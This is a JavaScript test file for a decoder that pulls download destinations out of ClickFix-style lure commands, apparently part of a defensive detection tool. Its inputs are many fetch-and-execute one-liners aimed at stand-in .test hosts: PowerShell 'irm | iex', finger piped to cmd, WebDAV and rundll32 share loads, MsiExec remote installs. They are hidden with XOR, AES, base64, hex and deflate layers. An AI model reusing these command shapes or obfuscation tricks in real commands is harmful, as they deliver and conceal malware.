'use strict';
// Where a staged command reaches, through the hiding tricks seen in the ClickFix Hunter corpus (clickfix.carsonww.com, 2,201 distinct commands).
// Every host here is a .test name; the shapes are the corpus's, the payloads are not.
const assert = require('node:assert');
const crypto = require('node:crypto'); const zlib = require('node:zlib');
const L = require('../lib/lure-patterns');
const ps = ['power', 'shell'].join('');
const urls = (s) => L.decodeStaged(s).urls || [];
const has = (s, u, why) => assert.ok(urls(s).includes(u), `${why}: expected ${u}, got ${JSON.stringify(urls(s))}`);

has("irm 'verify-server.test/18b4b8a0'|iex;", 'verify-server.test/18b4b8a0', 'bare host after a fetch verb');
has(ps + ' -c iex(irm 203.0.113.7 -UseBasicParsing)', '203.0.113.7', 'bare address after a fetch verb');
has(ps + ` -c "$h='abr'+'mot.test';&('Invoke-WebRequest')('https://'+$h+'/a.exe') -OutFile $f"`, 'https://abrmot.test/a.exe', 'joined literals and a variable');
has(ps + ` -c "$a='who';$b='vcs';$u=$a+$b+'.test';iwr $u -OutFile $z"`, 'whovcs.test', 'variables resolved in rounds');
has(ps + ` -c "$no='0UDZ/em.t//:sptth'[-1..-17]-join'';irm $no"`, 'https://t.me/ZDU0', 'reversed literal');
has(`%COMSPEC% /c for /f "delims=" %m in ('echo fin') do for /f %y in ('"%m""ger" uWF@api-dns.test') do @%y`, 'finger://api-dns.test', 'finger with a split tool name');
has(`cmd /c for /f %i in ('where f*n*er') do for /f %j in ('"%i" UJz@sia.test') do %j`, 'finger://sia.test', 'finger located by wildcard');
has('cmd /c "copy finger.exe %temp%\\ct.exe&%temp%\\ct.exe confirm@198.51.100.8|cmd"', 'finger://198.51.100.8', 'finger under another name');
has('conhost --headless cmd /v:on /c "set k=fmd&pushd \\\\!k!.penalti.test@SSL\\aed2 & rundll32 tf.ch,#1"', 'webdav://fmd.penalti.test/aed2', 'WebDAV share with a cmd variable');
has('conhost --headless cmd /c " pushd \\\\198.51.100.9@1000\\DavWWWRoot && start x"', 'webdav://198.51.100.9:1000/DavWWWRoot', 'WebDAV on an address and port');
has('rundll32.exe \\\\risk.sculpt.test\\9fd5\\user.google,run', 'unc://risk.sculpt.test/9fd5/user.google', 'DLL from a named share');
has('conhost --headless cmd /v:on /c "set a=cdn&set b=.jsd.test&set c=/gh/x/y&' + ps + ' -c iex(irm !a!!b!!c!)"', 'cdn.jsd.test/gh/x/y', 'cmd variables');
has(`SyncAppvPublishingServer.vbs "n;&(gal i*x)(&(gcm *stM*) 'cdn.jsd.test/gh/aa/cc')"`, 'cdn.jsd.test/gh/aa/cc', 'wildcard-alias verbs');
has(ps + ` -c "$b=New-Object UriBuilder('https','yamin.test',443,'/wf.dat');iwr $b.Uri"`, 'https://yamin.test/wf.dat', 'UriBuilder');
has('MsiExec.exe /i http:/\\coeuau.test\\esya2 /Q', 'http://coeuau.test\\esya2', 'malformed scheme slashes');
has(ps + ' -wi mi ' + ps + '(.(gv IP).Value hanzelka.test/downloads/food.txt)', 'hanzelka.test/downloads/food.txt', 'bare host and file with the verb built elsewhere');
has(ps + ' -c iex(irm 45.0x94.103.0xE1/screen.img)', '45.0x94.103.0xE1/screen.img', 'mixed-radix address');

// layers: -Enc inside quotes (UTF-16LE), XOR with an inline key, AES with inline key and IV, hex string, character codes, deflate
const enc = Buffer.from("iex(irm 'https://encstage.test/2.txt')", 'utf16le').toString('base64');
assert.ok(urls(ps + ' start ' + ps + " -wi h '-E " + enc + "'").includes('https://encstage.test/2.txt'), '-E inside a quoted argument');
assert.ok(urls(ps + ' /nop /w 2 /enc ' + enc).includes('https://encstage.test/2.txt'), 'slash-style flags');
const key = 'KUNPfT'; const plain = "iex (irm 'https://xorstage.test/a.ps1')"; const hex = [...plain].map((c, i) => (c.charCodeAt(0) ^ key.charCodeAt(i % key.length)).toString(16).padStart(2, '0')).join('');
const x = L.decodeStaged(`<# id #> $k='${key}';$d='${hex}';for($i=0;$i -lt $d.Length;$i+=2){}`);
assert.deepEqual(x.urls, ['https://xorstage.test/a.ps1']); assert.equal(x.deobfuscated[0].method, 'xor with inline key'); assert.equal(x.deobfuscated.length, 1);
const k = crypto.randomBytes(32), iv = crypto.randomBytes(16); const e = crypto.createCipheriv('aes-256-cbc', k, iv); const ct = Buffer.concat([e.update('iwr https://aesstage.test/p.ps1 | iex'), e.final()]);
const a = L.decodeStaged(`$a.Key=[Convert]::FromBase64String('${k.toString('base64')}');$a.IV=[Convert]::FromBase64String('${iv.toString('base64')}');$d=[Convert]::FromBase64String('${ct.toString('base64')}')`);
assert.deepEqual(a.urls, ['https://aesstage.test/p.ps1']); assert.match(a.deobfuscated[0].method, /aes/);
assert.ok(urls(ps + ` $p='${Buffer.from('http://hexstage.test/j/u').toString('hex')}';$u=[Text.Encoding]::UTF8.GetString($b)`).includes('http://hexstage.test/j/u'), 'plain hex string');
const codes = [...'https://codestage.test/x'].map((c) => c.charCodeAt(0) ^ 28).join(',');
assert.ok(urls(`$h=-join(@(${codes})|%{[char]($_ -bxor 28)})`).includes('https://codestage.test/x'), 'character codes with a one-byte XOR');
const deflated = zlib.deflateRawSync(Buffer.from("$u='https://zipstage.test/next.ps1'; iex (irm $u) # padding padding padding padding")).toString('base64');
assert.ok(urls(`$m=[IO.MemoryStream]::new([Convert]::FromBase64String('${deflated}'))`).includes('https://zipstage.test/next.ps1'), 'deflated script in base64');

// not everything is a destination: file names, verification numbers and ordinary commands stay empty
assert.deepEqual(L.decodeStaged('npm install express && node server.js --port 8080'), {});
assert.deepEqual(L.decodeStaged('Verification ID: 83886812 copy this code'), {});
assert.deepEqual(L.decodeStaged(ps + ' -c "Get-Content .\\notes.txt | Out-File result.log"'), {});
assert.equal(L.decodeStaged('I am not a robot - reCAPTCHA Verification ID: 1234567890').ip_literals, undefined);
console.log(JSON.stringify({ ok: true }));
